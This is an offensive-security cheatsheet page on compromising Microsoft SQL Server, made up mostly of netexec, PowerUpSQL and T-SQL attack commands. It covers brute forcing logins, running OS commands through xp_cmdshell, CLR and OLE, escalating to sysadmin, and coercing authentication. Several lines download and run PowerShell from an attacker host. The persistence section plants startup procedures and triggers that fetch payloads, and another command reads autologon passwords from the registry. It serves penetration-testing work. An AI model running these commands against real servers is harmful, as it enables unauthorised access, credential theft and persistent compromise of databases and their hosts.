---
title: "MSSQL"
slug: "mssql"
chapter: "microsoft"
priority: 2
editor: "markdown"
revisionCount: 1
id: 101
createdAt: "2026-12-22T16:31:09Z"
createdBy: "blackwasp"
updatedAt: "2026-12-22T16:31:09Z"
updatedBy: "blackwasp"
ownedBy: "blackwasp"
restricted: true
views: 0
---
This cheatsheet is built from numerous papers, GitHub repos and GitBook, blogs, HTB boxes and labs, and other resources found on the web or through my experience. This was originally a private page that I made public, so it is possible that I have copy/paste some parts from other places and I forgot to credit or modify. If it the case, you can contact me on my Twitter [**@BlWasp_**](https://twitter.com/BlWasp_).

I will try to put as many links as possible at the end of the page to direct to more complete resources.

## Enumeration

### Basic SQL Server queries for DB enumeration

```bash
netexec mssql $TARGET_ADDR -u $USERNAME -p $PASSWORD -M mssql_dumper
```

```powershell
# View all db in an instance
Get-SQLQuery -Instance $SQL_INSTANCE -Query "SELECT name FROM sys.databases"

# View all tables in a db
Get-SQLQuery -Instance $SQL_INSTANCE -Query "SELECT * FROM $DB_NAME.INFORMATION_SCHEMA.TABLES" 

# View all cols in all tables in a db
Get-SQLQuery -Instance $SQL_INSTANCE -Query "SELECT * FROM $DB_NAME.INFORMATION_SCHEMA.columns"

# View data in table
Get-SQLQuery -Instance $SQL_INSTANCE -Query "USE $DB_NAME; SELECT * FROM $TABLE_NAME"
```

Works also with `Get-SQLServerLinkCrawl` .

### Enumerate SPN / Find MSSQL servers

```bash
netexec mssql $TARGETS_FILE
```

```powershell
# TCP/UDP port scan
Get-SQLInstanceScanUDP

# Identify DB in the domain by enumerating the SPN
Get-SQLInstanceDomain

# Check for a Local DB on the current server
Get-SQLInstanceLocal
```

Then, PowerUpSQL is able to extract more information on the identified servers:

```powershell
Get-SQLInstanceDomain | Get-SQLServerInfo -Verbose
```

### Check Access / Login brute force

```bash
# Test AD accounts
netexec mssql $TARGET_ADDR -u $USERNAME -p $PASSWORD -d $DOMAIN

# Test a target-local Windows account using its actual computer name
netexec mssql $TARGET_ADDR -u $USERNAME -p $PASSWORD -d $TARGET_NETBIOS

# Test MSSQL accounts
netexec mssql $TARGET_ADDR -u $USERNAME -p $PASSWORD --local-auth
```

Then, with valid credentials, you can check the actual privileges:

```bash
netexec mssql $TARGETS_FILE -u $USERNAME -p $PASSWORD -M mssql_priv -o ACTION=enum_priv
```

```powershell
Get-SQLConnectionTestThreaded
Get-SQLInstanceDomain | Get-SQLConnectionTestThreaded -Verbose
Get-SQLInstanceDomain | Get-SQLConnectionTestThreaded -Username $USERNAME -Password $PASSWORD -Verbose

Invoke-SQLAuditPrivImpersonateLogin -Username $USERNAME -Password $PASSWORD -Instance $SQL_INSTANCE -Verbose
```

#### Enumerate database users

```bash
netexec mssql $TARGET_ADDR -u $USERNAME -p $PASSWORD -M enum_logins
```

```powershell
# Set the authorized server or server\instance; reuse this variable below
$SQL_INSTANCE = 'sql01.domain.local'
Get-SQLFuzzServerLogin -Instance $SQL_INSTANCE -Verbose
```

#### Check impersonation rights

```bash
netexec mssql $TARGET_ADDR -u $USERNAME -p $PASSWORD -M enum_impersonate
```

```powershell
Invoke-SQLAudit -Verbose -Instance $SQL_INSTANCE
```

### Enumerate SQL Server links

```powershell
Get-SQLServerLink -Instance $SQL_INSTANCE -Verbose
```

```sql
SELECT * FROM sys.servers;
```

#### Enumerate DB links

Next, after having identify server links, you can crawl the links to access other databases.

```bash
netexec mssql $TARGET_ADDR -u $USERNAME -p $PASSWORD -M enum_links
```

```powershell
Get-SQLServerLinkCrawl -Instance $SQL_INSTANCE -Verbose
```

```sql
SELECT * FROM OPENQUERY([<linked_server>], 'SELECT * FROM sys.servers');
```

### Enumerate domain users

Netexec and PowerUpSQL ship RID fuzzing functions to identify Active Directory account through MSSQL.

```bash
netexec mssql $TARGET_ADDR -u $USERNAME -p $PASSWORD --rid-brute
```

```powershell
Get-SQLFuzzDomainAccount -Instance $SQL_INSTANCE -StartId 500 -EndId 2000 -Verbose
```

## Commands execution

### xp\_cmdshell

```bash
# With sufficient privileges, enable xp_cmdshell
netexec mssql $TARGET_ADDR -u $USERNAME -p $PASSWORD -M enable_cmdshell -o ACTION=enable
# Enable xp_cmdshell on a linked MSSQL server
netexec mssql $TARGET_ADDR -u $USERNAME -p $PASSWORD -M link_enable_cmdshell -o LINKED_SERVER=$LINKED_SERVER

# Execute a system command on the server
netexec mssql $TARGET_ADDR -u $USERNAME -p $PASSWORD -x <cmd>
```

```sql
-- Linked instance; replace <linked_server> with the local link name
EXECUTE ('EXEC sp_configure ''show advanced options'', 1; RECONFIGURE; EXEC sp_configure ''xp_cmdshell'', 1; RECONFIGURE;') AT [<linked_server>];
-- Local instance
EXEC master..xp_cmdshell '<cmd>';
```

With PowerUpSQL:

```powershell
Invoke-SQLOSCmd -Username $USERNAME -Password $PASSWORD -Instance $SQL_INSTANCE –Command <cmd>
```

### Commands execution through DB links

```powershell
Get-SQLServerLinkCrawl -Instance $SQL_INSTANCE -Query "exec master..xp_cmdshell 'whoami'"
Get-SQLServerLinkCrawl -Instance $SQL_INSTANCE -Query 'exec master..xp_cmdshell "powershell -c iex (new-object net.webclient).downloadstring(''http://$ATTACKER_ADDR/pwn.ps1'')"'
```

For distributed queries, use balanced SQL string quoting and link names valid on each hop. This simpler query illustrates the syntax without implying that every provider can return `xp_cmdshell` results:

```bash
netexec mssql $TARGET_ADDR -u $USERNAME -p $PASSWORD -M link_xpcmd -o LINKED_SERVER=$LINKED_SERVER CMD=$CMD
```

```sql
SELECT * FROM OPENQUERY([<linked_server>], 'SELECT @@version AS version');
```

In parallel, with Netexec the `exec_on_link` module allows to execute SQL commands through SQL links instead of system commands.

### Extended Stored Procedure

To list the existing extended stored procedures:

```powershell
Get-SQLStoredProcedureXP -Instance $SQL_INSTANCE -Verbose
```

PowerUpSQL has a dedicated function to create a new DLL that can be used to create a new procedure:

```powershell
Create-SQLFileXpDll -OutFile ./xp_calc.dll -Command "calc.exe" -ExportName xp_calc

# Then, expose the DLL on a controlled SMB share and create the procedure
Get-SQLQuery -UserName $USERNAME -Password $PASSWORD –Instance $SQL_INSTANCE –Query "sp_addextendedproc 'xp_calc', '\\$ATTACKER_ADDR\share\xp_calc.dll'"
Get-SQLQuery -UserName $USERNAME -Password $PASSWORD –Instance $SQL_INSTANCE –Query "EXEC xp_calc"
```

### CLR Assemblies

```powershell
# Create C# code for the DLL, the DLL and SQL query with DLL as hexadecimal string
Create-SQLFileCLRDll -ProcedureName "runcmd" -OutFile runcmd -OutDir ./

# Execute command using CLR assembly
Invoke-SQLOSCLR -Username $USERNAME -Password $PASSWORD -Instance $SQL_INSTANCE –Command "<cmd>" -Verbose

# List all the stored procedures added using CLR
Get-SQLStoredProcedureCLR -Instance $SQL_INSTANCE -Verbose

# Obtain the hexadecimal bytes from the newly modified "cmd_exec.dll" file and generate the ALTER statement to overwrite an already existing procedure
Create-SQLFileCLRDll -Verbose -SourceDllPath .cmd_exec.dll
```

### Ole Automation Procedures

These examples use PowerUpSQL's OLE automation function, not its CLR function.

```powershell
Invoke-SQLOSOle -Username $USERNAME -Password $PASSWORD -Instance $SQL_INSTANCE -Command "whoami" -Verbose
Invoke-SQLOSOle -Username $USERNAME -Password $PASSWORD -Instance $SQL_INSTANCE -Command "powershell -e $BASE64_SCRIPT" -Verbose
```

### Agent Jobs

```powershell
Invoke-SQLOSCmdAgentJob -Subsystem PowerShell -Username $USERNAME -Password $PASSWORD -Instance $SQL_INSTANCE -Command "powershell -e $BASE64_SCRIPT" -Verbose
```

## Privilege Escalation

### Public to sysadmin - Impersonation

Can be achieved with **User Impersonation**, with `Execute AS` .

#### Check impersonation rights

```bash
netexec mssql $TARGETS_FILE -u $USERNAME -p $PASSWORD -M mssql_priv -o ACTION=enum_priv
```

```powershell
Invoke-SQLAuditPrivImpersonateLogin -Username $USERNAME -Password $PASSWORD -Instance $SQL_INSTANCE -Verbose
```

#### Impersonate an user

```bash
netexec mssql $TARGETS_FILE -u $USERNAME -p $PASSWORD -M mssql_priv -o ACTION=privesc
```

```powershell
Invoke-SQLAuditPrivImpersonateLogin -Username $USERNAME -Password $PASSWORD -Instance $SQL_INSTANCE -Exploit -Verbose

$SQL_LOGIN = '$TARGET_USER'
$escapedLogin = $SQL_LOGIN.Replace("'", "''")
Get-SQLQuery -Instance $SQL_INSTANCE -Query "EXECUTE AS LOGIN = '$escapedLogin'; SELECT SYSTEM_USER; REVERT;"
```

### Public to sysadmin - TRUSTWORTHY Database

#### Look for TRUSTWORTHY

```sql
SELECT name as database_name, SUSER_NAME(owner_sid) AS database_owner, is_trustworthy_on AS TRUSTWORTHY 
from sys.databases
```

With PowerUpSQL:

```powershell
Invoke-SQLAudit -Instance $SQL_INSTANCE -Verbose | Out-GridView
Invoke-SQLAuditPrivTrustworthy -Instance $SQL_INSTANCE -Verbose
```

#### Look for db\_owner role

```sql
use <database>
SELECT DP1.name AS DatabaseRoleName, isnull (DP2.name, 'No members') AS DatabaseUserName
FROM sys.database_role_members AS DRM 
RIGHT OUTER JOIN sys.database_principals AS DP1 
ON DRM.role_principal_id = DP1.principal_id 
LEFT OUTER JOIN sys.database_principals AS DP2 
ON DRM.member_principal_id = DP2.principal_id 
WHERE DP1.type = 'R'
ORDER BY DP1.name; 
```

#### EXECUTE AS

```sql
use <database>
GO
CREATE PROCEDURE sp_elevate_me
WITH EXECUTE AS OWNER
AS
EXEC sp_addsrvrolemember '$TARGET_USER','sysadmin'
GO
EXEC sp_elevate_me
```

Alternatively, everything can be automated with the following PowerShell script: https://raw.githubusercontent.com/nullbind/Powershellery/master/Stable-ish/MSSQL/Invoke-SqlServer-Escalate-Dbowner.psm1

```powershell
Invoke-SqlServerDbElevateDbOwner -SqlUser $USERNAME -SqlPass $PASSWORD -SqlServerInstance $SQL_INSTANCE
```

### Public to Service Account

#### UNC path injection

Like [this](active-directory.md#rbcd-from-mssql-server).

```bash
netexec mssql $TARGET_ADDR -u $USERNAME -p $PASSWORD -M mssql_coerce -o L=$ATTACKER_ADDR
```

```powershell
Invoke-SQLUncPathInjection -Verbose -CaptureIp $ATTACKER_ADDR
```

### Service Account to  SYSTEM

{% embed url="https://hideandsec.sh/books/windows-sNL/page/in-the-potato-family-i-want-them-all" %}

## Persistence

### Startup Stored Procedures

```sql
-- Create a stored procedure
USE master
GO
CREATE PROCEDURE sp_autops
AS
EXEC master..xp_cmdshell 'powershell -C "iex (new-object System.Net.WebClient).DownloadString(''http://webserver/payload.ps1'')"'
GO

-- Mark the stored procedure for automatic executio
EXEC sp_procoption @ProcName = 'sp_autops', @OptionName = 'startup', @OptionValue = 'on';
-- Now, whenever the SQL Server service is restarted, the sp_autops stored procedure will be executed thereby executing our PowerShell payload

-- List stored procedures marked for automatic execution:
SELECT [name] FROM sysobjects WHERE type = 'P' AND OBJECTPROPERTY(id, 'ExecIsStartUp') = 1;
```

### Triggers

#### DDL Triggers

```sql
CREATE Trigger [persistence_ddl_1]
ON ALL Server -- or DATABASE
FOR DDL_LOGIN_EVENTS -- See the docs below for events and event groups
AS
EXEC master..xp_cmdshell 'powershell -C "iex (new-object System.Net.WebClient).DownloadString(''http://webserver/payload.ps1'')"'
GO
```

#### DML Triggers

```sql
USE master
GRANT IMPERSONATE ON LOGIN::sa to [Public];
USE testdb
CREATE TRIGGER [persistence_dml_1]
ON testdb.dbo.datatable
FOR INSERT, UPDATE, DELETE AS
EXECUTE AS LOGIN = 'sa'
EXEC master..xp_cmdshell 'powershell -C "iex (new-object System.Net.WebClient).DownloadString(''http://webserver/payload.ps1'')"'
GO
```

#### Logon Triggers

```sql
CREATE Trigger [persistence_logon_1]
ON ALL SERVER WITH EXECUTE AS 'sa'
FOR LOGON
AS
BEGIN
IF ORIGINAL_LOGIN() = 'testuser'
EXEC master..xp_cmdshell 'powershell -C "iex (new-object System.Net.WebClient).DownloadString(''http://webserver/payload.ps1'')"'
END;
```

### Registry

Using `xp_regread` (as sysadmin) with PowerUpSQL. The below command reads auto logon password from registry.

```powershell
Get-SQLRecoverPwAutoLogon -Username sa -Password <password> -Instance <instance> -Verbose
```
